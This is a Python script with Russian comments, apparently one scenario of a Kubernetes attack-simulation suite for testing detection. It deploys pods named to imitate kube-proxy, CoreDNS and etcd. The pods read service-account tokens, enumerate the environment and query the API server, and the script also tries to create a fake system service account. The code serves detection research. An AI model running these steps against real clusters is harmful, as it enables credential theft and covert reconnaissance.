"""
s14_masquerading.py — T1036 Masquerading (Defense Evasion)
==========================================================

Атакующий создаёт вредоносные поды с именами, имитирующими системные
компоненты (kube-proxy, coredns, etcd), в user namespace.

Реальные аналоги: Siloscape (маскировка под системные контейнеры).

Ключевая особенность: сигнал выглядит «нормально» для метрик
(просто 3 пода), но аномален для audit (системные имена в
non-system namespace + recon activity внутри подов).

Ожидаемые сигналы:
  Audit:    feat_new_pod_count = 3 + попытка создать SA с system: префиксом
  Audit:    feat_secrets_access_count (чтение SA token из каждого пода)
  Network:  feat_dns_query_count (DNS lookups из подов)
  Metrics:  feat_pods_running +3
"""

import subprocess
import time

ATTACK_DURATION = 200  # 3+ минуты
POD_NAMES = [
    "kube-proxy-a1b2c",     # имитирует kube-proxy DaemonSet
    "coredns-x9y8z",        # имитирует CoreDNS Deployment
    "etcd-node01",          # имитирует etcd static pod
]

FAKE_SA_NAME = "system-kube-controller"  # попытка мимикрии под system SA


def _pod_manifest(pod_name: str) -> str:
    return f"""
apiVersion: v1
kind: Pod
metadata:
  name: {pod_name}
  labels:
    app: {pod_name}
    attack-scenario: s14-masquerading
spec:
  restartPolicy: Never
  containers:
  - name: masquerade
    image: curlimages/curl:latest
    command:
    - /bin/sh
    - -c
    - |
      echo "[masq] Pod '{pod_name}' started at $(date -u +%Y-%m-%dT%H:%M:%SZ)"
      echo "[masq] Mimicking system component..."

      # Phase 1: Read service account credentials
      echo "[masq] Reading SA token..."
      TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null | head -c 50)
      echo "[masq] Token prefix: $TOKEN..."
      cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt > /dev/null 2>&1

      # Phase 2: Environment enumeration (as a "system component" would)
      echo "[masq] Environment:"
      env | grep -i kube || true
      echo "[masq] Hostname: $(hostname)"

      # Phase 3: DNS lookups (legitimate-looking for system component)
      echo "[masq] DNS resolution..."
      nslookup kubernetes.default.svc.cluster.local 2>/dev/null || true
      nslookup kube-dns.kube-system.svc.cluster.local 2>/dev/null || true
      nslookup metrics-server.kube-system.svc.cluster.local 2>/dev/null || true

      # Phase 4: Internal API probing (as if system component checking health)
      echo "[masq] Probing internal services..."
      curl -s --max-time 3 -k https://kubernetes.default.svc/api/v1/namespaces \
        -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" 2>/dev/null | head -c 200 || true

      # Phase 5: Sleep to maintain presence
      echo "[masq] Maintaining presence..."
      sleep 120

      echo "[masq] Pod '{pod_name}' exiting."
    resources:
      requests:
        cpu: "50m"
        memory: "32Mi"
      limits:
        cpu: "100m"
        memory: "64Mi"
"""


SA_MANIFEST = f"""
apiVersion: v1
kind: ServiceAccount
metadata:
  name: {FAKE_SA_NAME}
  labels:
    attack-scenario: s14-masquerading
"""


def run(namespace: str = "default", dry_run: bool = False):
    print(f"[S14] Deploying masquerading pods in namespace '{namespace}'...")
    print(f"      Pods: {', '.join(POD_NAMES)}")
    print(f"      Fake SA: {FAKE_SA_NAME}")
    print(f"      Duration: {ATTACK_DURATION}s")

    # Step 1: Try to create a ServiceAccount with system-like name
    print("[S14] Step 1: Creating fake system ServiceAccount...")
    _kubectl_apply(SA_MANIFEST, namespace, dry_run)

    # Step 2: Deploy masquerading pods (staggered — 10s between each)
    print("[S14] Step 2: Deploying masquerading pods (staggered)...")
    for i, pod_name in enumerate(POD_NAMES):
        print(f"      Deploying {pod_name}...")
        _kubectl_apply(_pod_manifest(pod_name), namespace, dry_run)
        if not dry_run and i < len(POD_NAMES) - 1:
            time.sleep(10)

    if dry_run:
        print(f"[DRY] Would wait {ATTACK_DURATION}s for pods to finish")
        return

    # Wait for all pods to run
    print("[S14] Waiting for pods to start...")
    for pod_name in POD_NAMES:
        _wait_for_pod(pod_name, namespace, state="Running", timeout=60)

    print(f"[S14] All masquerading pods running. Waiting {ATTACK_DURATION}s...")
    time.sleep(ATTACK_DURATION)

    print("[S14] Attack duration passed. Cleaning up...")
    cleanup(namespace)


def cleanup(namespace: str = "default"):
    print("[S14] Deleting masquerading pods and fake SA...")
    for pod_name in POD_NAMES:
        subprocess.run(
            ["kubectl", "delete", "pod", pod_name, "-n", namespace,
             "--ignore-not-found", "--grace-period=0", "--force"],
            capture_output=True
        )
    subprocess.run(
        ["kubectl", "delete", "sa", FAKE_SA_NAME, "-n", namespace,
         "--ignore-not-found"],
        capture_output=True
    )
    print("[S14] Cleanup done.")


def _kubectl_apply(manifest: str, namespace: str, dry_run: bool):
    cmd = ["kubectl", "apply", "-n", namespace, "-f", "-"]
    if dry_run:
        print(f"[DRY] kubectl apply -n {namespace}")
        return
    result = subprocess.run(cmd, input=manifest.encode(), capture_output=True)
    if result.returncode != 0:
        stderr = result.stderr.decode()
        # SA creation may fail — that's expected and part of the attack signal
        if "forbidden" in stderr.lower() or "error" in stderr.lower():
            print(f"      [Expected] {stderr.strip()}")
        else:
            raise RuntimeError(f"kubectl apply failed: {stderr}")
    else:
        print(f"      {result.stdout.decode().strip()}")


def _wait_for_pod(name: str, namespace: str, state: str = "Running", timeout: int = 60):
    deadline = time.time() + timeout
    while time.time() < deadline:
        result = subprocess.run(
            ["kubectl", "get", "pod", name, "-n", namespace,
             "-o", "jsonpath={.status.phase}"],
            capture_output=True, text=True
        )
        phase = result.stdout.strip()
        if phase == state or phase == "Succeeded":
            print(f"      {name}: {phase} [OK]")
            return
        time.sleep(5)
    print(f"      [!] Timeout waiting for {name} {state}")
